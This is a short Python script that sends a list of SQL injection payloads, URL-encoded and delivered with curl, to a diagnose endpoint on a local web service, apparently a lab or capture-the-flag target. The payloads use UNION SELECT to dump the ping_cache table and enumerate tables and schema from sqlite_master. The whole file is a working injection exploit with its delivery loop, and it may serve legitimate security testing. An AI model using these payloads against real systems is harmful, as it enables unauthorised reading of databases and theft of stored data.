import subprocess
import urllib.parse

# Use a hostname that doesn't exist in cache, so only our UNION data shows
tests = [
    # Basic test - should only show our data
    "idonotexist' UNION SELECT 'test123'--",
    # Get all hostnames
    "idonotexist' UNION SELECT GROUP_CONCAT(hostname || ':' || result, '||') FROM ping_cache--",
    # Get sqlite_master
    "idonotexist' UNION SELECT GROUP_CONCAT(sql, '||') FROM sqlite_master WHERE type='table'--",
    # Get all results
    "idonotexist' UNION SELECT hostname FROM ping_cache--",
    # Try getting other tables
    "idonotexist' UNION SELECT name FROM sqlite_master WHERE type='table'--",
]

for t in tests:
    encoded = urllib.parse.quote(t, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Test: {t}")
    print(f"Response:\n{result.stdout}")
    print("=" * 60)

